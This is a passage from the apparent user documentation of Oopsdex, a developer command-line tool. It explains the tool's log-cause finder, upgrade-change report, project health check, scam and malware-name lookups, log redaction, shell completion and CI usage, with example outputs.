  terminal has its own. It is a private file in the folder for temporary files, which only you
  can read. It is deleted after an hour, and when you close the terminal. Nothing is sent
  anywhere.
- **Where it doesn't work:** on Windows, except in WSL. In the terminal of VS Code it does nothing,
  because it would switch off what VS Code adds there. Select the error instead, and choose
  **Oopsdex: Explain this error**. Bash 4.3 and older need a free `DEBUG` trap.
- **To switch it off,** delete the line and open a new terminal. For one shell only, start it
  with `OOPSDEX_HOOK_OFF=1 zsh`.

### The first error in a long log

The log of a CI job or a server can have thousands of lines, and many of them look like errors. The
last ones often only say that something before them failed. `oopsdex cause` reads the whole log and
names the one that made the rest fail:

```
$ oopsdex cause ci.log
GitHub Actions, 4,812 lines. It failed in the step "Run npm test".

● The first real error is in line 3,107:

    3105 | FAIL src/cart.test.ts > adds a product
  > 3107 | TypeError: Cannot read properties of undefined (reading 'price')
    3108 |  ❯ total src/cart.ts:14:22

  In your code: src/cart.ts:14

● JavaScript code uses a value that isn't there

  Cause: …

  Fix:   …

What came after it, and is only a result of it:

    3140 | npm error Lifecycle script `test` failed with error:
    3155 | Process completed with exit code 1.

Before it there are 2 lines that look like errors but didn't stop anything (first: line 212).
```

- **It works with** a file, what you pipe in, or `--clipboard`. `--json` is for scripts.
- **It knows the logs of** GitHub Actions, GitLab, Azure Pipelines, Jenkins, Docker, Docker Compose,
  Kubernetes and systemd, and what many compilers, test tools and package managers write.
- **Give it the whole log,** not only the end. It can have any size.
- **Nothing installed?** Paste the log on [the start page of the website](https://oopsdex.com/#error), or
  open the file there. It stays in your browser.
- **In the log of an app that runs all the time,** many errors have nothing to do with each other.
  There it names the one that came in and then repeats the most, and shows its first time.
- **It doesn't only know the errors of the handbook.** If the handbook has this one, you also get its
  cause and fix.
- **If another line can be the reason too, it says "probably".** For example, a script often goes on
  after `cat: .env: No such file or directory`. If nothing in the log failed, it says that, and the
  exit code is 1.
- **If the log doesn't say why,** you see the commands of the step that failed.
- **`--json` has more than the text:** the names of the tests that failed, the other errors in the
  same step, and the commands.
- **It hides passwords, keys and tokens** in the lines that it shows. Names, email addresses and IP
  addresses stay, so [look at it before you share it](#share-a-log-without-its-secrets).

Did it choose the wrong line? [Open an issue](https://github.com/ultradevx/oopsdex/issues/new/choose) with a
few lines of the log. Most tools need only
[one new line in a file](../CONTRIBUTING.md#teaching-oopsdex-a-new-log), and no Go.

## What an update changes

After a big update of a framework, some things work differently, and no error says so. `oopsdex changes`
reads which version your project uses, and shows what to look at before you update, or after it:

```console
$ oopsdex changes
This project uses Laravel 12.78.0 (composer.lock).
After an update to Laravel 13, 5 things work differently without an error.

   Deleted or hidden rows show up in a list
     in an updated app, an updated app with the new config files, a new app
     Look at:
       app/Shop.php:3
         $query->withTrashed()->where('title', 'like', '%Laravel%');
     oopsdex show nested-scope
```

The changes that your code shows signs of come first. Oopsdex looks at one line at a time, so it can
miss a place, and a line that it shows can be fine. If it sees the fix in your
project, like in your CSS, it says so and leaves the lines out. `--json` has all lines, and `--exclude` leaves out files and folders.

`oopsdex show` has an example and the fix. Every change ran on real apps with both versions. The
version comes from a list like `composer.lock` or `package-lock.json`. Nothing leaves your computer.

## Everything at once

`oopsdex doctor` looks at your project from every side that Oopsdex knows, and gives one line
for each. Below each problem, it names the command that shows the details:

```
$ oopsdex doctor
● my-shop: Laravel, PHP

✗ Code       1 possible security problem: A variable is put directly into an SQL query
             → oopsdex check
! Logs       1 known error in storage/logs/laravel.log
             → oopsdex explain storage/logs/laravel.log
✓ Addresses  the code talks to no outside address
✗ Packages   1 package with known security problems, like lodash 4.17.15
             → oopsdex packages
! Versions   PHP 8.1 gets no more security fixes
             → oopsdex check --online
✓ Services   Stripe and Docker Hub are up
✓ Oopsdex    you have the newest version, v0.16.0

● 2 problems and 2 warnings
  The command below each one shows the details.
```

- **✗ is a problem** to fix: risky code, packages or versions with known security problems,
  or a service that is down. **!** is a warning: errors in a log (which can be old), an
  outside address to look at, an old version without fixes, or an old copy of Oopsdex.
- `--offline` leaves out the four areas that need the internet. It never sends your code: only
  the names and versions of your packages go to OSV.dev and Packagist, as with
  `oopsdex packages`.
- `--exclude` leaves out folders, like `check`. `--json` is for scripts. It exits with 1 if
  there is a problem, and with 0 for warnings, so it also works in CI.

[For GitHub Actions](github-actions.md#the-report-of-your-project), there is `--markdown`.

## Check a message, and the name of a virus

Did you get a strange email, SMS or chat message? Copy it, and run:

```sh
oopsdex scam --clipboard
```

It shows the tricks in the message, and where each link really goes. You can also give the text in quotes, a file with it, or
pipe it in. It opens no link and sends nothing. It knows common tricks in English, so no sign never means that a message is real.

Your antivirus program shows a name? This says what it does:

```sh
oopsdex malware "Trojan:Win32/Wacatac.B!ml"
```

Many different things can have the same name, and sometimes it is a false alarm. Then it says so. `--json` works for both.

## Share a log without its secrets

Before you paste a log into an issue, a chat or an AI tool, let Oopsdex hide what others
shouldn't see. [On our website](https://oopsdex.com/share/), it works in your
browser without installing anything, and with the program:

```sh
oopsdex redact storage/logs/laravel.log --output safe.log
```

```
Login failed for ana@shop.io from 85.12.34.56     →  Login failed for [email-1] from [ip-1]
DATABASE_URL=postgresql://shop:Winter24@10.0.0.5   →  DATABASE_URL=postgresql://shop:[hidden]@10.0.0.5
Authorization: Bearer eyJhbGciOiJIUzI1NiJ9...       →  Authorization: Bearer [hidden]
open '/home/ana/shop/.env'                         →  open '/home/[user]/shop/.env'
```

- **It hides** passwords, keys and tokens (by their name, like `password=`, or by their shape,
  like `sk_live_...` or `AKIA...`), every cookie, the login in `Authorization:`, passwords in
  commands like `curl -u ana:...` or `--password ...`, private keys, email addresses, public
  IP addresses, user names in paths, card numbers (`[card]`) and IBANs (`[iban]`). A card
  number or IBAN is only hidden if its check digits are right, so order IDs and timestamps
  stay. A secret that it found is also hidden where it comes
  again without a name. Short and common words like `root` are not: nobody could read the log
  then.
- **The same address gets the same name,** like `[email-1]`, so you still see that the same
  visitor came back.
- **It keeps what helps to find the error:** private and local addresses like `127.0.0.1` or
  `10.0.0.5`, and every error message. `oopsdex explain safe.log` explains it as before.
- **You can keep a clue.** Sometimes the IP address of a blocked visitor is exactly what you
  need. `--keep` takes a list of `ips`, `emails` and `users` (user names in paths):

  ```sh
  oopsdex redact app.log --keep ips
  oopsdex redact app.log --keep ips,emails
  ```

  Passwords, keys, tokens, card numbers and IBANs are always hidden.
- **It never changes the log itself**, and it sends nothing anywhere. If something goes wrong,
  the file of `--output` stays as it was. Only you can read the new file. At the end, it says
  what it hid. Read the result before you share it: Oopsdex can miss secrets that it doesn't
  know.
- Without `--output`, it prints the result, also for what you pipe in:
  `cat app.log | oopsdex redact`. On Windows, use `--output` rather than `>`, which writes
  another encoding in PowerShell.

## Complete commands with the Tab key

To complete commands and entries with the Tab key, add one line to the settings of your
shell, and open a new terminal. Then `oopsdex show missing-a` + Tab gives `missing-app-key`.

| Shell | File | Line |
| --- | --- | --- |
| Bash | `~/.bashrc` | `eval "$(oopsdex completion bash)"` |
| Zsh | `~/.zshrc` | `eval "$(oopsdex completion zsh)"` |
| fish | `~/.config/fish/config.fish` | `oopsdex completion fish \| source` |
| PowerShell | the file that `$PROFILE` shows | `oopsdex completion powershell \| Out-String \| Invoke-Expression` |

## Scripts and CI

For scripts and CI, add `--json` to `explain`, `cause`, `run`, `check`, `packages`, `watch` or `show`. `explain` exits with 0 if
it knows the error and 1 if not, also if it only found a similar one. `cause` exits with 0 if it found the error that
made the rest fail, and 1 if nothing failed. `check` exits with 0 if it found nothing and 1 if
it found possible problems, and `packages` does the same. `watch` exits with 1 if there is an address that you should
look at. 2 always means that something went wrong.

In the JSON of `explain`, `check` and `show`, `tests` says what ran on a real app: the steps of the fix, the date and
the versions. `[]` means that nothing ran yet. A test without `steps` did a part of the fix, but nobody wrote down which
steps. The check of a plugin has no `tests`.

`oopsdex check --sarif` prints the same problems as
[SARIF](https://docs.oasis-open.org/sarif/sarif/v2.1.0/sarif-v2.1.0.html), which GitHub, GitLab and many editors read.
[In GitHub Actions](github-actions.md#show-the-problems-in-githubs-security-tab) says how to see them in the security tab.

## Outage check (prototype)

Sometimes the error isn't yours. This finds the cloud services a project uses
(GitHub, npm, Docker Hub, Vercel, OpenAI, Stripe…) and asks their public status
pages whether they are down. Unlike `explain`, it needs internet.

```sh
oopsdex scan path/to/your/project   # check the services a project uses
oopsdex status                      # check every service Oopsdex knows
oopsdex serve                       # the same as a web page at http://localhost:8080
```
